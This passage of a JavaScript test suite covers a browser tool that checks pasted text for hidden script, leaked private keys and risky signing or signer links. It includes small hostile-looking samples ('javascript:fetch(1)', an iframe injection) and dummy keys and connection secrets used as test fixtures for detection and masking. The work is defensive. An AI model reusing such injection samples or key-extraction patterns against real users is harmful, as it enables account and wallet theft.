  assert.match(JSON.stringify(r.rows), /thief@example.com/);
  assert.match(flagTitles(r), /zaps go/);
});
test('a deletion counts what it deletes', () => {
  const r = sign({ kind: 5, created_at: 1765900000, tags: [['e', 'a'.repeat(64)], ['e', 'b'.repeat(64)]], content: 'oops' });
  assert.match(JSON.stringify(r.rows), /"Events it asks to delete","value":"2"/);
});
test('a relay list shows the relays', () => {
  const r = sign({ kind: 10002, created_at: 1765900000, tags: [['r', 'wss://relay.example', 'write']], content: '' });
  assert.match(JSON.stringify(r.rows), /wss:\/\/relay.example/);
});
test('a plain note is information only and never called safe', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [['t', 'n' + 'ostr']], content: 'gm' });
  assert.strictEqual(r.level, 'info');
  assert.match(r.title, /Short text note/);
  assert.doesNotMatch(r.title + r.lines.join(' '), /\bsafe\b/i);
});
test('hidden code in the content is a red flag', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [], content: 'gm javascript:fetch(1)' });
  assert.strictEqual(r.level, 'high');
  assert.match(flagTitles(r), /In the content: javascript:/);
});
test('an event that would publish a private key is flagged and the key is hidden', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [], content: 'backup ' + NIP19_NSEC });
  assert.match(flagTitles(r), /Would publish a private key/);
  assertNoLeak(r, NIP19_NSEC.slice(5), 'nsec in event');
});
test('reads a NIP-46 sign_event request with the event as a JSON string', () => {
  const inner = JSON.stringify({ kind: 3, created_at: 1765900000, tags: [], content: '' });
  const r = sign({ id: 'abc', method: 'sign_event', params: [inner] });
  assert.match(r.title, /Follow list/);
  assert.match(r.lines.join(' '), /NIP-46/);
  assert.strictEqual(r.level, 'high');
});
test('a NIP-46 decrypt request warns that it reads a private message', () => {
  const r = sign({ id: '1', method: 'nip44_decrypt', params: [NIP19_NPUB_HEX, 'ciphertext'] });
  assert.match(flagTitles(r), /read your private messages/);
});
test('a NIP-46 connect request hides its secret', () => {
  const r = sign({ id: '1', method: 'connect', params: [NIP19_NPUB_HEX, 'connect-secret-123456', 'sign_event:1'] });
  assertNoLeak(r, 'connect-secret-123456', 'connect secret');
});
test('unknown kinds are not guessed', () => {
  const r = sign({ kind: 4242, created_at: 1765900000, tags: [], content: '' });
  assert.match(r.title, /Unknown kind/);
  assert.match(r.lines.join(' '), /will not guess/);
});
test('bad JSON and unrecognised objects return an error, not a guess', () => {
  assert.strictEqual(PasteChecks.explainSigningRequest('{nope').level, 'error');
  assert.strictEqual(sign({ hello: 1 }).level, 'error');
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: remote signer link explainer');
// ---------------------------------------------------------------------------
const SIGNER_PUB = '83f3b2ae6aa368e8275397b9c26cf550101d63ebaab900d19dd4a4429f5ad8f5';

test('decodes a bunker link and flags broad permissions', () => {
  const r = PasteChecks.explainSignerLink('bunker://' + SIGNER_PUB + '?relay=wss://relay.example.com&secret=bunker-secret-987654&perms=sign_event,nip04_decrypt');
  assert.strictEqual(r.level, 'high');
  assert.match(JSON.stringify(r.rows), new RegExp(SIGNER_PUB));
  assert.match(flagTitles(r), /sign any kind/);
  assert.match(flagTitles(r), /read your private messages \(nip04_decrypt\)/);
  assert.match(flagTitles(r), /connection secret/);
  assertNoLeak(r, 'bunker-secret-987654', 'bunker secret');
});
test('decodes the app login example from the NIP-46 docs', () => {
  const link = 'n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss%3A%2F%2Frelay1.example.com&perms=nip44_encrypt%2Cnip44_decrypt%2Csign_event%3A13%2Csign_event%3A14%2Csign_event%3A1059&name=My+Client&secret=0s8j2djs&relay=wss%3A%2F%2Frelay2.example2.com';
  const r = PasteChecks.explainSignerLink(link);
  const rows = JSON.stringify(r.rows);
  assert.match(rows, /relay1\.example\.com/);
  assert.match(rows, /relay2\.example2\.com/);
  assert.match(rows, /My Client/);
  assert.match(rows, /sign_event:14/);
  assert.doesNotMatch(flagTitles(r), /sign any kind/);
  assert.ok(rows.indexOf('0s8j2djs') === -1, 'the secret must be hidden');
});
test('a kind-limited sign_event to a high impact kind is flagged', () => {
  const r = PasteChecks.explainSignerLink('n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss://r.example&secret=abc12345&perms=sign_event:3');
  assert.match(flagTitles(r), /high-impact kind \(3/);
});
test('a link with no permissions or a non-https app address gets a caution', () => {
  const r = PasteChecks.explainSignerLink('n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss://r.example&secret=abc12345&url=http://app.example');
  assert.match(flagTitles(r), /No permissions listed/);
  assert.match(flagTitles(r), /not https/);
});
test('a non signer link is an error', () => {
  assert.strictEqual(PasteChecks.explainSignerLink('https://example.com').level, 'error');
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: page wiring');
// ---------------------------------------------------------------------------
test('homepage has one Paste checks tab with five sub-tools, and loads paste-checks.js before app.js', () => {
  const html = readRoot('index.html');
  assert.match(html, /<a href="#paste-checks" role="tab"[^>]*>Paste checks<\/a>/);
  ['hidden-code', 'key-leak', 'wallet-link', 'signing-request', 'signer-link'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
    assert.ok(html.indexOf('href="#' + id + '"') !== -1, id);
  });
  assert.ok(html.indexOf('src="js/paste-checks.js"') !== -1 && html.indexOf('src="js/paste-checks.js"') < html.indexOf('src="js/app.js"'));
  assert.match(html, /Do not paste your private key/);
});
test('the main tab bar still has exactly six tabs', () => {
  const nav = readRoot('index.html').split('<nav class="wrap tool-nav"')[1].split('</nav>')[0];
  assert.strictEqual((nav.match(/role="tab"/g) || []).length, 6);
});
test('paste-checks.js and app.js use no innerHTML, storage or network calls', () => {
  ['js/paste-checks.js', 'js/app.js'].forEach((file) => {
    // Drop comments and quoted strings: words inside messages, such as "fetch(", are not calls.
    const code = readRoot(file)
      .replace(/\/\*[\s\S]*?\*\//g, '')
      .replace(/'(?:[^'\\\n]|\\.)*'/g, "''")
      .replace(/\/\/.*$/gm, '');
    assert.doesNotMatch(code, /\.innerHTML|outerHTML|insertAdjacentHTML|document\.write/, file);
    assert.doesNotMatch(code, /localStorage|sessionStorage|indexedDB|document\.cookie/, file);
    assert.doesNotMatch(code, /\bfetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon|EventSource/, file);
  });
});
test('every textarea turns off spellcheck so no browser spell service sees pasted text', () => {
  const html = readRoot('index.html');
  const areas = html.match(/<textarea\b[^>]*>/g) || [];
  assert.ok(areas.length >= 8);
  areas.forEach((t) => assert.match(t, /spellcheck="false"/, t));
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: naming, anchors and 0x keys');
// ---------------------------------------------------------------------------
const ETH_HEX = '67dea2ed018072d675f5415ecfaed7d2597555e202d85b3d65ea4e58d2d92ffa';

test('flags an Ethereum-style 0x + 64 hex key, hidden, at the position of the 0x', () => {
  const r = PasteChecks.findKeys('wallet export\npk 0x' + ETH_HEX);
  assert.strictEqual(r.level, 'high');
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].type, 'hex0x');
  assert.strictEqual(r.found[0].line, 2);
  assert.strictEqual(r.found[0].column, 4);
  assert.strictEqual(r.found[0].masked, '0x•••• (64 hex characters, hidden)');
  assertNoLeak(r, ETH_HEX, '0x key');
});
test('an unlabelled 0x + 64 hex value is a caution, a labelled transaction hash is ignored', () => {
  const loose = PasteChecks.findKeys('see 0x' + ETH_HEX);
  assert.strictEqual(loose.level, 'caution');
  assertNoLeak(loose, ETH_HEX, '0x value');
  assert.strictEqual(PasteChecks.findKeys('tx hash: 0x' + ETH_HEX).found.length, 0);
});
test('a 0x address (40 hex) is not reported as a key', () => {
  assert.strictEqual(PasteChecks.findKeys('send to 0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed').found.length, 0);
});
test('finds a 0x key written with JSON escapes', () => {
  const r = PasteChecks.findKeys('{"pk":"\\u0030x' + ETH_HEX + '"}');
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].type, 'hex0x');
  assert.strictEqual(r.level, 'high');
  assertNoLeak(r, ETH_HEX, 'escaped 0x key');
});
test('"private key:" before a hex key counts as labelled', () => {
  assert.strictEqual(PasteChecks.findKeys('Private key: ' + ETH_HEX).level, 'high');
});

test('the tab is called "Paste checks" and the five tools have general names', () => {
  const html = readRoot('index.html');
  assert.match(html, /<a href="#paste-checks" role="tab"[^>]*>Paste checks<\/a>/);
  const panel = html.slice(html.indexOf('<section id="paste-checks"'), html.indexOf('</section>', html.indexOf('<section id="paste-checks"')));
  ['Hidden code checker', 'Private key leak warner', 'Wallet connection link explainer', 'Signing request explainer', 'Remote signer link explainer'].forEach((name) => {
    assert.ok(panel.indexOf('<h3>' + name + '</h3>') !== -1, name);
  });
});
test('new anchors exist for the tab and each tool', () => {
  const html = readRoot('index.html');
  ['paste-checks', 'hidden-code', 'key-leak', 'wallet-link', 'signing-request', 'signer-link'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
    assert.ok(html.indexOf('href="#' + id + '"') !== -1, 'link to ' + id);
  });
});
test('the report page links to the new #paste-checks anchor with the general name', () => {
  const report = readRoot('n' + 'ostr-report/index.html');
  assert.match(report, /<a href="\.\.\/#paste-checks">Paste checks in the Calm in chaos toolkit<\/a>/);
  assert.doesNotMatch(report, /\.\.\/#n[a-z]{4}-tools/);
});

// Visible text only: drop comments, code samples and tags (so ids, hrefs and src are left out).
function visibleText(fragment) {
  return fragment
    .replace(/<!--[\s\S]*?-->/g, ' ')
    .replace(/<code>[\s\S]*?<\/code>/g, ' ')
    .replace(/<[^>]+>/g, ' ');
}
test('the visible text of the Paste checks tab never names the platform, with no exceptions', () => {
  const html = readRoot('index.html');
  const start = html.indexOf('<section id="paste-checks"');
  const panel = html.slice(start, html.indexOf('</section>', start));
  assert.doesNotMatch(visibleText(panel), new RegExp('n' + 'ostr', 'i'));
  const nav = html.split('<nav class="wrap tool-nav"')[1].split('</nav>')[0];
  assert.doesNotMatch(visibleText(nav), new RegExp('n' + 'ostr', 'i'));
});
test('the homepage meta, OG and Twitter descriptions never name the platform', () => {
  const html = readRoot('index.html');
  const metas = [...html.matchAll(/<meta (?:name|property)="(?:description|og:[a-z:]+|twitter:[a-z:]+)" content="([^"]*)"/g)].map((m) => m[1]);
  assert.ok(metas.length >= 6);
  metas.forEach((m) => assert.doesNotMatch(m, new RegExp('n' + 'ostr', 'i'), m));
});
test('result messages never name the platform, with no exceptions', () => {
  const P = '83f3b2ae6aa368e8275397b9c26cf550101d63ebaab900d19dd4a4429f5ad8f5';
  const samples = [
    PasteChecks.findKeys('x ' + NIP19_NSEC), PasteChecks.findKeys('here ' + ETH_HEX), PasteChecks.findKeys('nothing'),
    PasteChecks.inspectNote(JSON.stringify({ kind: 1, content: '<iframe src=x></iframe>', tags: [] })),
    PasteChecks.explainNwc('hello'), PasteChecks.explainNwc('n' + 'ostr+walletconnect://b889ff5b1513b641e2a139f661a661364979c5beee91842f8f0ef42ab558e9d4?relay=wss://r&secret=' + '7'.repeat(64)),
    PasteChecks.explainSigningRequest('{"a":1}'), PasteChecks.explainSigningRequest(JSON.stringify({ kind: 3, tags: [], content: '' })),
    PasteChecks.explainSignerLink('hello'), PasteChecks.explainSignerLink('n' + 'ostrconnect://' + P + '?relay=wss://r'), PasteChecks.explainSignerLink('bunker://' + P + '?relay=wss://r')
  ];
  samples.forEach((r) => {
    const copy = JSON.parse(JSON.stringify(r));
    // Evidence copied from the pasted text is the user's own text.
    const text = JSON.stringify({ title: copy.title, lines: copy.lines, notes: copy.notes, rows: copy.rows, flags: copy.flags.map((f) => ({ title: f.title, why: f.why })) })
      .replace(new RegExp('n' + 'ostr' + '\\+walletconnect:\\/\\/|' + 'n' + 'ostr' + 'connect:\\/\\/', 'gi'), '');
    assert.doesNotMatch(text, new RegExp('n' + 'ostr', 'i'), text.slice(0, 200));
  });
});
test('the README tool list does not brand the checks as PasteChecks', () => {
  const readme = readRoot('README.md');
  const list = readme.slice(readme.indexOf('* **Paste checks.**'), readme.indexOf('* **Seed phrase and signing red flags.**'));
  assert.ok(list.length > 100);
  const withoutCode = list.replace(/\x60[^\x60]*\x60/g, ' ');
  assert.doesNotMatch(withoutCode, new RegExp('n' + 'ostr', 'i'));
});


// ---------------------------------------------------------------------------
console.log('\nShipped files: nothing names the platform');
// ---------------------------------------------------------------------------
test('no shipped file outside the report folder names the platform, except the homepage report card', () => {
  const word = new RegExp('n' + 'ostr', 'i');
  const skipDirs = new Set(['.git', 'node_modules', 'n' + 'ostr-report']);
  const files = [];
  (function walk(dir) {
    fs.readdirSync(path.join(root, dir), { withFileTypes: true }).forEach((e) => {
      const rel = dir ? dir + '/' + e.name : e.name;
      if (e.isDirectory()) { if (!skipDirs.has(e.name)) walk(rel); }
      else files.push(rel);
    });
  })('');
  assert.ok(files.indexOf('index.html') !== -1 && files.indexOf('js/paste-checks.js') !== -1);
  assert.ok(files.indexOf('js/n' + 'ostr.js') === -1, 'old file name still present');
  const allowed = ['href="' + 'n' + 'ostr-report/' + '"', 'When a ' + 'N' + 'ostr' + ' note runs hidden code'];
  const bad = [];
  files.forEach((rel) => {
    if (word.test(rel)) bad.push(rel + ' (file name)');
    if (/\.(png|jpe?g|gif|webp|ico|woff2?)$/i.test(rel)) return;
    let text = fs.readFileSync(path.join(root, rel), 'utf8');
    if (rel === 'index.html') allowed.forEach((a) => { text = text.split(a).join(''); });
    if (rel === 'tests/run.js') {
      // Only the section that checks the report page may name it.
      const from = text.indexOf("console.log('\\n" + 'N' + 'ostr' + " report page');");
      const to = text.indexOf("console.log('\\nPaste checks: bech32');");
      assert.ok(from !== -1 && to > from, 'report test section markers');
      text = text.slice(0, from) + text.slice(to);
    }
    text.split('\n').forEach((line, i) => { if (word.test(line)) bad.push(rel + ':' + (i + 1) + ': ' + line.trim().slice(0, 120)); });
  });
  assert.deepStrictEqual(bad, []);
  // The homepage card itself must still be there, exactly once each.
  const home = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  allowed.forEach((a) => assert.strictEqual(home.split(a).length - 1, 1, a));
});
test('the old anchor aliases are gone from the page and from app.js', () => {
  const html = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(root, 'js/app.js'), 'utf8');
  assert.doesNotMatch(html, /anchor-alias/);
  assert.doesNotMatch(app, /OLD_ANCHORS/);
});

console.log('\n' + passed + ' passed, ' + failed + ' failed\n');
process.exit(failed === 0 ? 0 : 1);
